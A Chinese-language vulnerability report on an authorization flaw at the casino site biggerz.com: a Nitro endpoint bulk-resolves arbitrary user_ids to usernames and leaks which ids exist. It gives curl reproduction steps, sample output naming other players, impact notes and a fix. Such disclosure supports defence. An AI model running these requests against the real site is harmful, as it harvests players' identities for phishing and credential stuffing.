# biggerz /nitro/usernames/resolve 批量 user_id → username 越权解析（普通玩家会话）

## 0. 一句话
Nitro server route `POST /nitro/usernames/resolve` 只按传入的 user_id 数组查库，不校验这些 id 与当前会话的归属关系。任意自建普通玩家 `_casino_session` 可一次批量把任意 user_id 解析成用户名；不存在的 id 静默丢弃，因此同时是 user_id 存在性 oracle。写侧（改名）有唯一性校验，缺陷限定为读侧越权。

## 1. 前置条件
- 目标：`https://www.biggerz.com`（Nitro server routes 前缀 `/nitro/*`）。
- 一个自建普通玩家账号的 `_casino_session` Cookie（无任何后台/运营权限）。注册后 `GET https://api.biggerz.com/api/player` 应 200，返回自己的 id / currency / 权限位。
- `curl -sS --noproxy '*'` 直连；该站走平台 mitm 代理会出现响应改写/会话异常，是常见假阴性来源。
- 待解析的 user_id：可从站内邀请/推荐列表、客服工单、排行榜、活动页接口等处的数字 id 收集。

## 2. 复现步骤

### 步骤 0：会话自证（确认是普通玩家，不是管理员）
```bash
H='https://www.biggerz.com'
CK='_casino_session=<自建玩家JWT>'
curl -sS --noproxy '*' -H "Cookie: $CK" -w '\n[http=%{http_code} %{size_download}B]\n' \
  'https://api.biggerz.com/api/player'
```
期望 200 / 约 1.2KB，含自己的 `id`、币种（如 AED）、无管理权限字段。

### 步骤 1：读自己的用户名作基线
```bash
curl -sS --noproxy '*' -H "Cookie: $CK" -w '\n[http=%{http_code} %{size_download}B]\n' \
  "$H/nitro/username/me"
```
期望 200，正文即当前账号用户名（如 `rgco415739`）。

### 步骤 2（主判据）：批量解析任意 id
```bash
curl -sS --noproxy '*' -X POST "$H/nitro/usernames/resolve" \
  -H "Cookie: $CK" -H 'Content-Type: application/json' \
  --data-binary '{"ids":["137715","137155","1","2","12"]}' \
  -w '\n[http=%{http_code} %{size_download}B]\n'
```
命中形态：`HTTP/2 200` / 约 69B / JSON map：
```json
{"1":"player3705608","137155":"kycA1794236837","137715":"rgco415739"}
```
`137715` 必须等于步骤 1 读到的自己的用户名（证明同一命名空间、请求真实生效）；`137155` 与当前会话无关却被原样解析 → 越权成立。`2` / `12` 不在返回里 → 这两个 id 不存在，接口顺带构成存在性 oracle。

### 步骤 3：写侧边界（务必做，避免过度定级）
```bash
curl -sS --noproxy '*' -X PUT "$H/nitro/username/me" \
  -H "Cookie: $CK" -H 'Content-Type: application/json' \
  --data-binary '{"username":"p12348"}' -w '\n[http=%{http_code} %{size_download}B]\n'
```
期望 `409`（用户名已被占用）→ 改名接口有唯一性校验、写侧不越权。

## 3. 判据（同时成立）
1. 普通玩家会话调用 `POST /nitro/usernames/resolve` 返回 200，且返回中包含**非本人**的 user_id→username 映射；
2. 返回的本人映射与 `GET /nitro/username/me` 一致（排除硬编码/演示数据）；
3. 不存在的 id 被静默省略（返回条数 < 请求条数），可用作存在性 oracle；
4. 全程无任何管理员/运营权限。

## 4. 影响
- 任意普通玩家可批量把内部数字 user_id 还原为登录用户名，直接支撑撞库/钓鱼/客服社工；`kyc` 前缀用户名还可反推 KYC 流程身份。
- user_id 存在性 oracle：可判定某 id 是否注册（配合邀请/推荐/工单号）。
- 纯读不改数据（写侧 409 已证），定级 medium。

## 5. 常见失败原因
- `401/403`：`_casino_session` 过期或未被接受；重新登录取新 Cookie，确认无多余空格/引号。
- 404 或 HTML：Nitro 路由被下线/改名；用前端 chunk grep `usernames/resolve` 复核真实路径。
- 只返回自己的 id：服务端已加归属过滤（修复），不要再试。
- 返回空 map：ids 全是无效 id，先用步骤 1 的本人 id 做正向对照。
- 走代理导致 200→000/403：一律 `--noproxy '*'`；Python 用 `requests.Session().trust_env=False`。

## 6. 修复建议
`resolve` 必须按会话裁剪：只允许解析与自己有业务关系的 id（好友/推荐下线/同活动），或返回脱敏显示名；不要把「id 列表查询」做成开放批量接口。